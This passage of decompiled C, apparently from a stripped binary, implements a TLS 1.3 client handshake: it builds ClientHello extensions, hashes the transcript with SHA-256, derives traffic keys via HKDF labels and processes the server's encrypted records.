            **(undefined1 **)(puVar31 + -0x1828) = 2;
            lVar24 = uVar20 + 8;
            uVar20 = uVar20 + 9;
            *puVar30 = 0x68;
            goto LAB_0040d945;
          }
          iVar17 = *(int *)(puVar31 + -0x17b8);
          puVar31[uVar20 - 0x1014] = 0;
          puVar31[uVar20 - 0x1013] = 0x10;
          puVar31[uVar20 - 0x1012] = 0;
          if (iVar17 == 0) {
            puVar7 = *(undefined1 **)(puVar31 + -0x1830);
            *puVar36 = 0xe;
            *puVar2 = 0;
            *puVar7 = 0xc;
            **(undefined1 **)(puVar31 + -0x1828) = 2;
            uVar41 = uVar20 + 10;
            *puVar30 = 0x68;
            uVar25 = 0x1000;
            if (0xfff < uVar41) {
              uVar25 = uVar41;
            }
            puVar31[uVar20 - 0x100c] = 0x32;
            lVar24 = uVar20 - 0x100a;
            puVar31[uVar20 - 0x100b] = 8;
            uVar20 = uVar20 + 0x12;
            *(undefined8 *)(puVar31 + -0x1860) = 0x40d56b;
            FUN_0045c2a0(puVar31 + lVar24,"http/1.1",8,uVar25 - uVar41);
          }
          else {
            puVar7 = *(undefined1 **)(puVar31 + -0x1830);
            *puVar36 = 0xb;
            *puVar2 = 0;
            *puVar7 = 9;
            **(undefined1 **)(puVar31 + -0x1828) = 8;
            uVar25 = 0x1000;
            if (0xfff < uVar41) {
              uVar25 = uVar41;
            }
            uVar20 = uVar20 + 0xf;
            *(undefined8 *)(puVar31 + -0x1860) = 0x40d510;
            FUN_0045c2a0(puVar30,"http/1.1",8,uVar25 - uVar41);
          }
          break;
        case 0x12:
          puVar31[uVar20 - 0x1014] = 0;
          puVar31[uVar20 - 0x1013] = 0x12;
          goto LAB_0040d413;
        case 0x15:
          if (uVar20 - *(long *)(puVar31 + -0x1840) <
              *(long *)(&DAT_005197d8 + (ulong)bVar23 * 0x118) - 4U) {
            lVar37 = (*(long *)(&DAT_005197d8 + (ulong)bVar23 * 0x118) - 4U) +
                     *(long *)(puVar31 + -0x1840);
            uVar41 = uVar20 + 4;
            puVar31[uVar20 - 0x1014] = 0;
            puVar31[uVar20 - 0x1013] = 0x15;
            lVar24 = uVar20 - 0x1010;
            lVar28 = lVar37 - uVar20;
            uVar25 = 0x1000;
            if (0xfff < uVar41) {
              uVar25 = uVar41;
            }
            puVar31[uVar20 - 0x1012] = (char)((ulong)lVar28 >> 8);
            puVar31[uVar20 - 0x1011] = (char)lVar28;
            uVar20 = lVar37 + 4;
            *(undefined8 *)(puVar31 + -0x1860) = 0x40da4e;
            FUN_0045c300(puVar31 + lVar24,0,lVar28,uVar25 - uVar41);
          }
          break;
        case 0x17:
          puVar31[uVar20 - 0x1014] = 0;
          puVar31[uVar20 - 0x1013] = 0x17;
          goto LAB_0040d413;
        case 0x1b:
          puVar31[uVar20 - 0x1014] = 0;
          puVar31[uVar20 - 0x1013] = 0x1b;
          iVar17 = *(int *)(&DAT_005197f4 + (ulong)bVar23 * 0x118);
          puVar31[uVar20 - 0x1012] = (char)((uint)(iVar17 * 2 + 1) >> 8);
          cVar12 = (char)iVar17 * '\x02';
          puVar31[uVar20 - 0x1010] = cVar12;
          puVar31[uVar20 - 0x1011] = cVar12 + '\x01';
          lVar24 = *(long *)(puVar31 + -0x1838) + uVar20;
          for (lVar28 = 0; (int)lVar28 < iVar17; lVar28 = lVar28 + 1) {
            uVar11 = (&DAT_005197f0)[lVar28 + lVar43];
            *(undefined1 *)(lVar24 + 5) = 0;
            *(undefined1 *)(lVar24 + 6) = uVar11;
            lVar24 = lVar24 + 2;
          }
          lVar24 = (long)iVar17;
          if (iVar17 < 0) {
            lVar24 = 0;
          }
          uVar20 = uVar20 + 5 + lVar24 * 2;
          break;
        case 0x1c:
          puVar31[uVar20 - 0x1014] = 0;
          puVar31[uVar20 - 0x1013] = 0x1c;
          puVar31[uVar20 - 0x1012] = 0;
          puVar31[uVar20 - 0x1011] = 2;
          puVar31[uVar20 - 0x1010] = 0x40;
          goto LAB_0040d88a;
        case 0x22:
          lVar24 = uVar20 - 0x100d;
          puVar31[uVar20 - 0x1014] = 0;
          puVar31[uVar20 - 0x1013] = 0x22;
          puVar31[uVar20 - 0x1012] = 0;
          puVar31[uVar20 - 0x1011] = 4;
          puVar31[uVar20 - 0x1010] = 0;
          puVar31[uVar20 - 0x100f] = 2;
          puVar31[uVar20 - 0x100e] = 4;
          uVar20 = uVar20 + 8;
          puVar31[lVar24] = 3;
          break;
        case 0x23:
          puVar31[uVar20 - 0x1014] = 0;
          puVar31[uVar20 - 0x1013] = 0x23;
LAB_0040d413:
          puVar31[uVar20 - 0x1012] = 0;
          lVar24 = uVar20 + 3;
          uVar20 = uVar20 + 4;
LAB_0040d164:
          puVar31[lVar24 + -0x1014] = 0;
          break;
        case 0x2b:
          puVar31[uVar20 - 0x1014] = 0;
          puVar31[uVar20 - 0x1013] = 0x2b;
          puVar31[uVar20 - 0x1012] = 0;
          iVar17 = *(int *)(&DAT_0051980c + (ulong)bVar23 * 0x118);
          cVar12 = (iVar17 == 0) * -2;
          puVar31[uVar20 - 0x1010] = cVar12 + '\x06';
          puVar31[uVar20 - 0x1011] = cVar12 + '\a';
          lVar24 = uVar20 + 5;
          if (iVar17 != 0) {
            uVar11 = puVar31[-0x17b0];
            puVar31[uVar20 - 0x100f] = (char)((uint)*(undefined4 *)(puVar31 + -0x17b0) >> 8);
            lVar24 = uVar20 + 7;
            puVar31[uVar20 - 0x100e] = uVar11;
          }
          puVar31[lVar24 + -0x1014] = 3;
          uVar20 = lVar24 + 4;
          puVar31[lVar24 + -0x1013] = 4;
          puVar31[lVar24 + -0x1012] = 3;
          puVar31[lVar24 + -0x1011] = 3;
          break;
        case 0x2d:
          puVar31[uVar20 - 0x1014] = 0;
          puVar31[uVar20 - 0x1013] = 0x2d;
          puVar31[uVar20 - 0x1012] = 0;
          puVar31[uVar20 - 0x1011] = 2;
          puVar31[uVar20 - 0x1010] = 1;
LAB_0040d88a:
          puVar31[uVar20 - 0x100f] = 1;
          uVar20 = uVar20 + 6;
          break;
        case 0x33:
          puVar31[uVar20 - 0x1014] = 0;
          lVar24 = uVar20 + 6;
          puVar31[uVar20 - 0x1013] = 0x33;
          puVar31[uVar20 - 0x1012] = 0;
          puVar31[uVar20 - 0x1010] = 0;
          iVar17 = *(int *)(&DAT_00519808 + (ulong)bVar23 * 0x118);
          cVar12 = ('\x02' - (iVar17 == 0)) * '$';
          puVar31[uVar20 - 0x100f] = cVar12;
          puVar31[uVar20 - 0x1011] = cVar12 + '\x02';
          if (iVar17 != 0) {
            lVar24 = uVar20 + 0x2a;
            puVar31[uVar20 - 0x100e] = (char)((uint)*(undefined4 *)(puVar31 + -0x1858) >> 8);
            uVar11 = puVar31[-0x1858];
            puVar31[uVar20 - 0x100c] = 0;
            puVar31[uVar20 - 0x100d] = uVar11;
            puVar31[uVar20 - 0x100b] = 0x20;
            *(undefined8 *)(puVar31 + -0x1860) = 0x40d802;
            FUN_0040b395(puVar31 + (uVar20 - 0x100a),0x20);
          }
          uVar41 = lVar24 + 4;
          puVar31[lVar24 + -0x1014] = 0;
          puVar31[lVar24 + -0x1013] = 0x1d;
          uVar25 = 0x1000;
          if (0xfff < uVar41) {
            uVar25 = uVar41;
          }
          uVar20 = lVar24 + 0x24;
          puVar31[lVar24 + -0x1012] = 0;
          puVar31[lVar24 + -0x1011] = 0x20;
          *(undefined8 *)(puVar31 + -0x1860) = 0x40d859;
          FUN_0045c2a0(puVar31 + lVar24 + -0x1010,puVar31 + -0x14d9,0x20,uVar25 - uVar41);
        }
switchD_0040d2bd_caseD_c:
        *(long *)(puVar31 + -0x1848) = *(long *)(puVar31 + -0x1848) + 1;
      }
      lVar24 = *(long *)(puVar31 + -0x1840);
      *(undefined2 *)(puVar31 + -0x14) = 1;
      puVar31[*(long *)(puVar31 + -0x17a8) + -0x1014] = (char)(uVar20 - lVar24 >> 8);
      puVar31[*(long *)(puVar31 + -0x1820) + -0x1011] = (char)(uVar20 - lVar24);
      iVar17 = (int)uVar20;
      if (0x1000 < uVar20) {
        iVar17 = -1;
      }
      lVar24 = (long)(iVar17 + 4);
      *(ushort *)(puVar31 + -0x12) = CONCAT11((char)iVar17,(char)((uint)iVar17 >> 8));
      *(undefined8 *)(puVar31 + -0x1860) = 0x40dacb;
      FUN_0045c2a0(puVar31 + -0x10,puVar31 + -0x1014,(long)iVar17,0x1000);
      *(undefined8 *)(puVar31 + -0x1860) = 0x40dade;
      iVar17 = FUN_0040b30b(iVar15,0x16,puVar31 + -0x14,lVar24);
      if (iVar17 != -1) {
        uVar44 = 0;
        *(undefined8 *)(puVar31 + -0x16e8) = 0;
        *(undefined8 *)(puVar31 + -0x1748) = 0xbb67ae856a09e667;
        *(undefined8 *)(puVar31 + -0x1740) = 0xa54ff53a3c6ef372;
        *(undefined8 *)(puVar31 + -0x1738) = 0x9b05688c510e527f;
        *(undefined8 *)(puVar31 + -0x1730) = 0x5be0cd191f83d9ab;
        *(undefined4 *)(puVar31 + -0x16e0) = 0;
        *(undefined8 *)(puVar31 + -0x1860) = 0x40db5f;
        FUN_0040a7d8(puVar31 + -0x1748,puVar31 + -0x14,lVar24);
        *(undefined8 *)(puVar31 + -0x1860) = 0x40db80;
        iVar17 = FUN_0040b438(iVar15,puVar31 + -0x178d,puVar31 + 0xff0,puVar31 + -0x1788,0x2000);
        if (((iVar17 != -1) && (puVar31[-0x178d] != '\x15')) && (puVar31[-0x178d] == '\x16')) {
          uVar29 = *(ulong *)(puVar31 + -0x1788);
          *(undefined8 *)(puVar31 + -0x1860) = 0x40dbba;
          FUN_0040a7d8(puVar31 + -0x1748,puVar31 + 0xff0,uVar29);
          if (((3 < uVar29) && (puVar31[0xff0] == '\x02')) && (*(short *)(puVar31 + 0xff4) == 0x303)
             ) {
            uVar41 = (ulong)(byte)puVar31[0x1016];
            uVar20 = uVar41 + 0x28;
            if (uVar20 <= uVar29 - 4) {
              bVar10 = false;
              uVar11 = puVar31[uVar41 + 0x1017];
              uVar16 = *(undefined4 *)(puVar31 + -0x1748);
              *(undefined8 *)(puVar31 + -0x1479) = 0;
              *(undefined8 *)(puVar31 + -0x1471) = 0;
              uVar4 = puVar31[uVar41 + 0x101a];
              *(undefined4 *)(puVar31 + -0x1848) = *(undefined4 *)(puVar31 + -0x1744);
              *(undefined8 *)(puVar31 + -0x1469) = 0;
              *(undefined8 *)(puVar31 + -0x1461) = 0;
              *(undefined4 *)(puVar31 + -0x1858) = *(undefined4 *)(puVar31 + -0x1740);
              *(undefined4 *)(puVar31 + -0x17d0) = *(undefined4 *)(puVar31 + -0x173c);
              *(undefined4 *)(puVar31 + -0x1820) = *(undefined4 *)(puVar31 + -0x1738);
              *(undefined4 *)(puVar31 + -0x1840) = *(undefined4 *)(puVar31 + -0x1734);
              *(undefined4 *)(puVar31 + -0x1828) = *(undefined4 *)(puVar31 + -0x1730);
              *(undefined4 *)(puVar31 + -0x1830) = *(undefined4 *)(puVar31 + -0x172c);
              *(undefined8 *)(puVar31 + -0x1838) = *(undefined8 *)(puVar31 + -0x16e8);
              *(undefined4 *)(puVar31 + -0x1850) = *(undefined4 *)(puVar31 + -0x16e0);
              uVar5 = puVar31[uVar41 + 0x101b];
              *(ushort *)(puVar31 + -0x17c8) = CONCAT11(uVar11,puVar31[uVar41 + 0x1018]);
              uVar41 = CONCAT11(uVar4,uVar5) + uVar20;
              for (; uVar20 + 4 <= uVar41; uVar20 = (ulong)CONCAT11(uVar4,uVar11) + uVar20 + 4) {
                uVar11 = puVar31[uVar20 + 0xff7];
                uVar4 = puVar31[uVar20 + 0xff6];
                uVar6 = CONCAT11(uVar4,uVar11);
                if ((CONCAT11(puVar31[uVar20 + 0xff4],puVar31[uVar20 + 0xff5]) == 0x33) &&
                   (0x23 < uVar6)) {
                  uVar32 = *(undefined8 *)((long)(puVar31 + uVar20 + 0xffc) + 8);
                  bVar10 = true;
                  *(undefined8 *)(puVar31 + -0x1479) = *(undefined8 *)(puVar31 + uVar20 + 0xffc);
                  *(undefined8 *)(puVar31 + -0x1471) = uVar32;
                  puVar33 = (undefined4 *)(puVar31 + uVar20 + 0x100c);
                  uVar45 = puVar33[1];
                  uVar8 = puVar33[2];
                  uVar9 = puVar33[3];
                  *(undefined4 *)(puVar31 + -0x1469) = *puVar33;
                  *(undefined4 *)(puVar31 + -0x1465) = uVar45;
                  *(undefined4 *)(puVar31 + -0x1461) = uVar8;
                  *(undefined4 *)(puVar31 + -0x145d) = uVar9;
                }
                else if ((CONCAT11(puVar31[uVar20 + 0xff4],puVar31[uVar20 + 0xff5]) == 0x10) &&
                        (((2 < uVar6 && (puVar31[uVar20 + 0xff8] == '\x02')) &&
                         (puVar31[uVar20 + 0xff9] == 'h')))) {
                  uVar44 = uVar44 | puVar31[uVar20 + 0xffa] == '2';
                }
              }
              if ((ushort)((short)*(undefined4 *)(puVar31 + -0x17c8) + 0xecffU) < 5) {
                if (bVar10) {
                  *(undefined8 *)(puVar31 + -0x1860) = 0x40dda8;
                  FUN_00403398(puVar31 + -0x1519,puVar31 + -0x1459,puVar31 + -0x1479);
                  puVar33 = (undefined4 *)(puVar31 + -0x1519);
                  for (lVar24 = 8; lVar24 != 0; lVar24 = lVar24 + -1) {
                    *puVar33 = 0;
                    puVar33 = puVar33 + (ulong)bVar46 * -2 + 1;
                  }
                  puVar33 = (undefined4 *)(puVar31 + -0x1748);
                  puVar34 = (undefined4 *)(puVar31 + -0x16d8);
                  for (lVar24 = 0x1c; lVar24 != 0; lVar24 = lVar24 + -1) {
                    *puVar34 = *puVar33;
                    puVar33 = puVar33 + (ulong)bVar46 * -2 + 1;
                    puVar34 = puVar34 + (ulong)bVar46 * -2 + 1;
                  }
                  *(undefined1 **)(puVar31 + -0x1818) = puVar31 + -0x1439;
                  *(undefined8 *)(puVar31 + -0x1860) = 0x40ddf0;
                  FUN_0040a82a(puVar31 + -0x16d8,puVar31 + -0x1439);
                  *(undefined8 *)(puVar31 + -0x1608) = 0xbb67ae856a09e667;
                  *(undefined8 *)(puVar31 + -0x1600) = 0xa54ff53a3c6ef372;
                  *(undefined8 *)(puVar31 + -0x15f8) = 0x9b05688c510e527f;
                  *(undefined8 *)(puVar31 + -0x15f0) = 0x5be0cd191f83d9ab;
                  *(undefined4 *)(puVar31 + -0x15a0) = 0;
                  *(undefined1 **)(puVar31 + -0x1808) = puVar31 + -0x1419;
                  *(undefined8 *)(puVar31 + -0x15a8) = 0;
                  *(undefined8 *)(puVar31 + -0x1860) = 0x40de6b;
                  FUN_0040a82a(puVar31 + -0x1608,puVar31 + -0x1419);
                  *(undefined8 *)(puVar31 + -0x13f9) = 0;
                  *(undefined8 *)(puVar31 + -0x13f1) = 0;
                  *(undefined8 *)(puVar31 + -0x13e9) = 0;
                  *(undefined8 *)(puVar31 + -0x13e1) = 0;
                  *(undefined8 *)(puVar31 + -0x1860) = 0x40de92;
                  FUN_0040c2b9(0,0,puVar31 + -0x13f9,puVar31 + -0x13d9);
                  puVar30 = puVar31 + -0x1399;
                  *(undefined1 **)(puVar31 + -0x1810) = puVar31 + -0x13b9;
                  *(undefined8 *)(puVar31 + -0x1860) = 0x40dec6;
                  FUN_0040c0e5(puVar31 + -0x13d9,"derived",*(undefined8 *)(puVar31 + -0x1808),0x20,
                               puVar31 + -0x13b9,0x20);
                  *(undefined8 *)(puVar31 + -0x1860) = 0x40dee0;
                  FUN_0040c2b9(*(undefined8 *)(puVar31 + -0x1810),0x20,puVar31 + -0x1459,puVar30);
                  puVar33 = (undefined4 *)(puVar31 + -0x1459);
                  for (lVar24 = 8; lVar24 != 0; lVar24 = lVar24 + -1) {
                    *puVar33 = 0;
                    puVar33 = puVar33 + (ulong)bVar46 * -2 + 1;
                  }
                  *(undefined8 *)(puVar31 + -0x1860) = 0x40df18;
                  FUN_0040c0e5(puVar30,"c hs traffic",*(undefined8 *)(puVar31 + -0x1818),0x20,
                               puVar31 + -0x1379,0x20);
                  uVar32 = 0x20;
                  *(undefined8 *)(puVar31 + -0x1860) = 0x40df44;
                  FUN_0040c0e5(puVar30,"s hs traffic",*(undefined8 *)(puVar31 + -0x1818),0x20,
                               puVar31 + -0x1359,0x20);
                  if (*(short *)(puVar31 + -0x17c8) == 0x1301) {
                    uVar32 = 0x10;
                  }
                  lVar24 = 0;
                  *(undefined8 *)(puVar31 + -0x1860) = 0x40df7d;
                  FUN_0040c0e5(puVar31 + -0x1379,&DAT_00513b85,0,0,puVar31 + -0x1339,uVar32);
                  *(undefined8 *)(puVar31 + -0x1860) = 0x40dfa3;
                  FUN_0040c0e5(puVar31 + -0x1379,&DAT_00513b89,0,0,puVar31 + -0x1531,0xc);
                  *(undefined8 *)(puVar31 + -0x1860) = 0x40dfc6;
                  FUN_0040c0e5(puVar31 + -0x1359,&DAT_00513b85,0,0,puVar31 + -0x1319,uVar32);
                  *(undefined8 *)(puVar31 + -0x1860) = 0x40dfec;
                  FUN_0040c0e5(puVar31 + -0x1359,&DAT_00513b89,0,0,puVar31 + -0x1525,0xc);
                  *(undefined1 **)(puVar31 + -0x1818) = puVar31 + -0x1788;
                  while( true ) {
                    uVar42 = 0x2000;
                    puVar30 = puVar31 + 0xff0;
                    *(undefined8 *)(puVar31 + -0x1860) = 0x40e01f;
                    iVar17 = FUN_0040b438(iVar15,puVar31 + -0x178d,puVar30,
                                          *(undefined8 *)(puVar31 + -0x1818));
                    if ((iVar17 == -1) || (puVar31[-0x178d] == '\x15')) break;
                    if (puVar31[-0x178d] == '\x17') {
                      puVar31[0x2ff2] = 3;
                      *(undefined2 *)(puVar31 + 0x2ff0) = 0x317;
                      *(ushort *)(puVar31 + 0x2ff3) =
                           CONCAT11((char)*(undefined4 *)(puVar31 + -0x1788),
                                    (char)((uint)*(undefined4 *)(puVar31 + -0x1788) >> 8));
                      if (*(short *)(puVar31 + -0x17c8) == 0x1301) {
                        *(undefined8 *)(puVar31 + -0x1860) = *(undefined8 *)(puVar31 + -0x1788);
                        *(undefined1 **)(puVar31 + -0x1868) = puVar30;
                        *(undefined8 *)(puVar31 + -0x1870) = 0x40e0a4;
                        iVar17 = FUN_0040b6e3(puVar31 + -0x1319,0x10,puVar31 + -0x1525,lVar24,
                                              puVar31 + 0x2ff0,5);
                      }
                      else {
                        *(undefined8 *)(puVar31 + -0x1860) = uVar42;
                        *(undefined8 *)(puVar31 + -0x1868) = *(undefined8 *)(puVar31 + -0x1788);
                        *(undefined8 *)(puVar31 + -0x1870) = 0x40e0ba;
                        iVar17 = FUN_0040b4fd(puVar31 + -0x1319,puVar31 + -0x1525,lVar24,
                                              puVar31 + 0x2ff0,5,puVar30);
                      }
                      if (-1 < iVar17) {
                        *(undefined4 *)(puVar31 + -0x1748) = uVar16;
                        uVar29 = (ulong)(iVar17 + -1);
                        *(undefined4 *)(puVar31 + -0x1744) = *(undefined4 *)(puVar31 + -0x1848);
                        *(undefined4 *)(puVar31 + -0x1740) = *(undefined4 *)(puVar31 + -0x1858);
                        *(undefined4 *)(puVar31 + -0x173c) = *(undefined4 *)(puVar31 + -0x17d0);
                        *(undefined4 *)(puVar31 + -0x1738) = *(undefined4 *)(puVar31 + -0x1820);
                        *(undefined4 *)(puVar31 + -0x1734) = *(undefined4 *)(puVar31 + -0x1840);
                        *(undefined4 *)(puVar31 + -0x1730) = *(undefined4 *)(puVar31 + -0x1828);
                        *(undefined4 *)(puVar31 + -0x172c) = *(undefined4 *)(puVar31 + -0x1830);
                        *(undefined8 *)(puVar31 + -0x16e8) = *(undefined8 *)(puVar31 + -0x1838);
                        *(undefined4 *)(puVar31 + -0x16e0) = *(undefined4 *)(puVar31 + -0x1850);
                        *(undefined8 *)(puVar31 + -0x1860) = 0x40e153;
                        FUN_0040a7d8(puVar31 + -0x1748,puVar31 + 0xff0,uVar29,
                                     *(undefined8 *)(puVar31 + -0x1868));
                        lVar28 = 0;
LAB_0040e155:
                        uVar20 = lVar28 + 4;
                        if (uVar20 <= uVar29) {
                          uVar41 = (ulong)(byte)puVar31[lVar28 + 0xff1] << 0x10 |
                                   (ulong)(byte)puVar31[lVar28 + 0xff2] << 8 |
                                   (ulong)(byte)puVar31[lVar28 + 0xff3];
                          if (((puVar31[lVar28 + 0xff0] == '\b') &&
                              (uVar25 = uVar20 + uVar41, uVar25 <= uVar29)) &&
                             (uVar21 = lVar28 + 6, uVar21 <= uVar25)) {
                            uVar27 = CONCAT11(puVar31[lVar28 + 0xff4],puVar31[lVar28 + 0xff5]) +
                                     uVar21;
                            if (uVar25 < CONCAT11(puVar31[lVar28 + 0xff4],puVar31[lVar28 + 0xff5]) +
                                         uVar21) {
                              uVar27 = uVar25;
                            }
                            for (; uVar21 + 4 <= uVar27;
                                uVar21 = (ulong)CONCAT11(puVar31[uVar21 + 0xff2],
                                                         puVar31[uVar21 + 0xff3]) + uVar21 + 4) {
                              if ((((CONCAT11(puVar31[uVar21 + 0xff0],puVar31[uVar21 + 0xff1]) ==
                                     0x10) &&
                                   (4 < CONCAT11(puVar31[uVar21 + 0xff2],puVar31[uVar21 + 0xff3])))
                                  && (puVar31[uVar21 + 0xff6] == '\x02')) &&
                                 (puVar31[uVar21 + 0xff7] == 'h')) {
                                uVar44 = uVar44 | puVar31[uVar21 + 0xff8] == '2';
                              }
                            }
                          }
                          if ((puVar31[lVar28 + 0xff0] != '\x14') || (uVar41 != 0x20))
                          goto LAB_0040e259;
                          puVar33 = (undefined4 *)(puVar31 + -0x1748);
                          puVar34 = (undefined4 *)(puVar31 + -0x16d8);
                          for (lVar24 = 0x1c; lVar24 != 0; lVar24 = lVar24 + -1) {
                            *puVar34 = *puVar33;
                            puVar33 = puVar33 + (ulong)bVar46 * -2 + 1;
                            puVar34 = puVar34 + (ulong)bVar46 * -2 + 1;
                          }
                          *(undefined1 **)(puVar31 + -0x1850) = puVar31 + -0x16d8;
                          puVar30 = puVar31 + -0x1274;
                          puVar36 = puVar31 + 0x2ff0;
                          *(undefined8 *)(puVar31 + -0x1860) = 0x40f818;
                          FUN_0040a82a(puVar31 + -0x16d8,puVar31 + -0x12f9);
                          *(undefined8 *)(puVar31 + -0x1860) = 0x40f847;
                          FUN_0040c0e5(puVar31 + -0x1399,"derived",puVar31 + -0x1419,0x20,
                                       puVar31 + -0x12d4,0x20);
                          *(undefined8 *)(puVar31 + -0x1860) = 0x40f869;
                          FUN_0040c2b9(puVar31 + -0x12d4,0x20,puVar31 + -0x13f9,puVar31 + -0x12a4);
                          *(undefined8 *)(puVar31 + -0x1860) = 0x40f893;
                          FUN_0040c0e5(puVar31 + -0x12a4,"c ap traffic",puVar31 + -0x12f9,0x20,
                                       puVar30,0x20);
                          *(undefined1 **)(puVar31 + -0x1858) = puVar31 + -0x1234;
                          *(undefined8 *)(puVar31 + -0x1860) = 0x40f8c9;
                          FUN_0040c0e5(puVar31 + -0x12a4,"s ap traffic",puVar31 + -0x12f9,0x20,
                                       puVar31 + -0x1234,0x20);
                          *(undefined8 *)(puVar31 + -0x1860) = 0x40f8ef;
                          FUN_0040c0e5(puVar31 + -0x1379,"finished",0,0,puVar31 + -0x11f4,0x20);
                          puVar33 = *(undefined4 **)(puVar31 + -0x1850);
                          puVar34 = (undefined4 *)(puVar31 + -0x1748);
                          puVar39 = puVar33;
                          for (lVar24 = 0x1c; lVar24 != 0; lVar24 = lVar24 + -1) {
                            *puVar39 = *puVar34;
                            puVar34 = puVar34 + (ulong)bVar46 * -2 + 1;
                            puVar39 = puVar39 + (ulong)bVar46 * -2 + 1;
                          }
                          *(undefined8 *)(puVar31 + -0x1860) = 0x40f916;
                          FUN_0040a82a(puVar33,puVar31 + -0x12f9);
                          *(undefined8 *)(puVar31 + -0x1860) = 0x40f93d;
                          FUN_0040bf4d(puVar31 + -0x11f4,0x20,puVar31 + -0x12f9,0x20,
                                       puVar31 + -0x11b4);
                          *(undefined4 *)(puVar31 + -0x1174) = 0x20000014;
                          puVar31[-0x1150] = 0x16;
                          *(undefined8 *)(puVar31 + -0x1170) = *(undefined8 *)(puVar31 + -0x11b4);
                          *(undefined8 *)(puVar31 + -0x1168) = *(undefined8 *)(puVar31 + -0x11ac);
                          *(undefined4 *)(puVar31 + -0x1536) = 0x30317;
                          puVar31[-0x1532] = 0x35;
                          *(undefined4 *)(puVar31 + -0x1160) = *(undefined4 *)(puVar31 + -0x11a4);
                          *(undefined4 *)(puVar31 + -0x115c) = *(undefined4 *)(puVar31 + -0x11a0);
                          *(undefined4 *)(puVar31 + -0x1158) = *(undefined4 *)(puVar31 + -0x119c);
                          *(undefined4 *)(puVar31 + -0x1154) = *(undefined4 *)(puVar31 + -0x1198);
                          if (*(short *)(puVar31 + -0x17c8) == 0x1301) {
                            *(undefined1 **)(puVar31 + -0x1860) = puVar31 + -0x1778;
                            *(undefined1 **)(puVar31 + -0x1868) = puVar36;
                            *(undefined8 *)(puVar31 + -0x1870) = 0x25;
                            *(undefined1 **)(puVar31 + -0x1878) = puVar31 + -0x1174;
                            *(undefined8 *)(puVar31 + -0x1880) = 0x40f9d4;
                            FUN_0040bac0(puVar31 + -0x1339,0x10,puVar31 + -0x1531,0,
                                         puVar31 + -0x1536,5);
                          }
                          else {
                            *(undefined8 *)(puVar31 + -0x1860) = extraout_RDX_00;
                            *(undefined1 **)(puVar31 + -0x1868) = puVar31 + -0x1778;
                            *(undefined1 **)(puVar31 + -0x1870) = puVar36;
                            *(undefined8 *)(puVar31 + -0x1878) = 0x25;
                            *(undefined8 *)(puVar31 + -0x1880) = 0x40f9f0;
                            FUN_0040b909(puVar31 + -0x1339,puVar31 + -0x1531,0,puVar31 + -0x1536,5,
                                         puVar31 + -0x1174);
                          }
                          *(undefined8 *)(puVar31 + -0x1860) = 0x40fa0c;
                          FUN_0040b30b(iVar15,0x17,puVar36,*(undefined8 *)(puVar31 + -0x1778));
                          *(undefined8 *)(puVar31 + -0x1860) = 0x40fa16;
                          piVar22 = (int *)FUN_0043c4b0(0x5098);
                          if (piVar22 != (int *)0x0) {
                            *piVar22 = iVar15;
                            uVar16 = *(undefined4 *)(puVar31 + -0x17c8);
                            *(undefined2 *)((long)piVar22 + 6) = 0x304;
                            *(short *)(piVar22 + 1) = (short)uVar16;
                            uVar11 = puVar31[-0x178f];
                            piVar22[0x1d] = uVar44;
                            *(undefined1 *)(piVar22 + 0x1c) = uVar11;
                            *(undefined8 *)(puVar31 + -0x1860) = 0x40fa5e;
                            FUN_0040c0e5(puVar30,&DAT_00513b85,0,0,piVar22 + 2,uVar32);
                            *(undefined8 *)(puVar31 + -0x1860) = 0x40fa7b;
                            FUN_0040c0e5(puVar30,&DAT_00513b89,0,0,piVar22 + 10,0xc);
                            *(undefined8 *)(puVar31 + -0x1860) = 0x40fa96;
                            FUN_0040c0e5(*(undefined8 *)(puVar31 + -0x1858),&DAT_00513b85,0,0,
                                         piVar22 + 0xd,uVar32);
                            *(undefined8 *)(puVar31 + -0x1860) = 0x40fab4;
                            FUN_0040c0e5(*(undefined8 *)(puVar31 + -0x1858),&DAT_00513b89,0,0,
                                         piVar22 + 0x15,0xc);
                            piVar22[0x18] = 0;
                            piVar22[0x19] = 0;
                            piVar22[0x1a] = 0;
                            piVar22[0x1b] = 0;
                            goto LAB_0040f78b;
                          }
                          break;
                        }
                        uVar16 = *(undefined4 *)(puVar31 + -0x1748);
                        lVar24 = lVar24 + 1;
                        *(undefined4 *)(puVar31 + -0x1848) = *(undefined4 *)(puVar31 + -0x1744);
                        *(undefined4 *)(puVar31 + -0x1858) = *(undefined4 *)(puVar31 + -0x1740);
                        *(undefined4 *)(puVar31 + -0x17d0) = *(undefined4 *)(puVar31 + -0x173c);
                        *(undefined4 *)(puVar31 + -0x1820) = *(undefined4 *)(puVar31 + -0x1738);
                        *(undefined4 *)(puVar31 + -0x1840) = *(undefined4 *)(puVar31 + -0x1734);
                        *(undefined4 *)(puVar31 + -0x1828) = *(undefined4 *)(puVar31 + -0x1730);
                        *(undefined4 *)(puVar31 + -0x1830) = *(undefined4 *)(puVar31 + -0x172c);
                        *(undefined8 *)(puVar31 + -0x1838) = *(undefined8 *)(puVar31 + -0x16e8);
                        *(undefined4 *)(puVar31 + -0x1850) = *(undefined4 *)(puVar31 + -0x16e0);
                      }
                    }
                  }
                }
              }
              else {
                *(undefined8 *)(puVar31 + -0x1860) = 0x40e277;
                iVar17 = FUN_0040b0ac(*(undefined2 *)(puVar31 + -0x17c8),puVar31 + -0x1778);
                if (iVar17 != -1) {
                  iVar17 = *(int *)(puVar31 + -6000);
                  *(undefined4 *)(puVar31 + -0x17b8) = *(undefined4 *)(puVar31 + -0x1778);
                  *(undefined4 *)(puVar31 + -0x17b4) = *(undefined4 *)(puVar31 + -0x1774);
                  *(undefined4 *)(puVar31 + -0x17a8) = 0;
                  for (lVar28 = extraout_RDX; lVar28 + 4U <= uVar41;
                      lVar28 = (ulong)CONCAT11(uVar11,uVar4) + lVar28 + 4U) {
                    uVar11 = puVar31[lVar28 + 0xff6];
                    uVar4 = puVar31[lVar28 + 0xff7];
                    if (((CONCAT11(puVar31[lVar28 + 0xff4],puVar31[lVar28 + 0xff5]) == 0x10) &&
                        (4 < CONCAT11(uVar11,uVar4))) &&
                       ((puVar31[lVar28 + 0xffa] == '\x02' && (puVar31[lVar28 + 0xffb] == 'h')))) {
                      *(uint *)(puVar31 + -0x17a8) =
                           *(uint *)(puVar31 + -0x17a8) | (uint)(puVar31[lVar28 + 0xffc] == '2');
                    }
                  }
                  *(undefined8 *)(puVar31 + -0x13d9) = *(undefined8 *)(puVar31 + 0xff6);
                  *(undefined8 *)(puVar31 + -0x13d1) = *(undefined8 *)(puVar31 + 0xffe);
                  *(undefined4 *)(puVar31 + -0x13c9) = *(undefined4 *)(puVar31 + 0x1006);
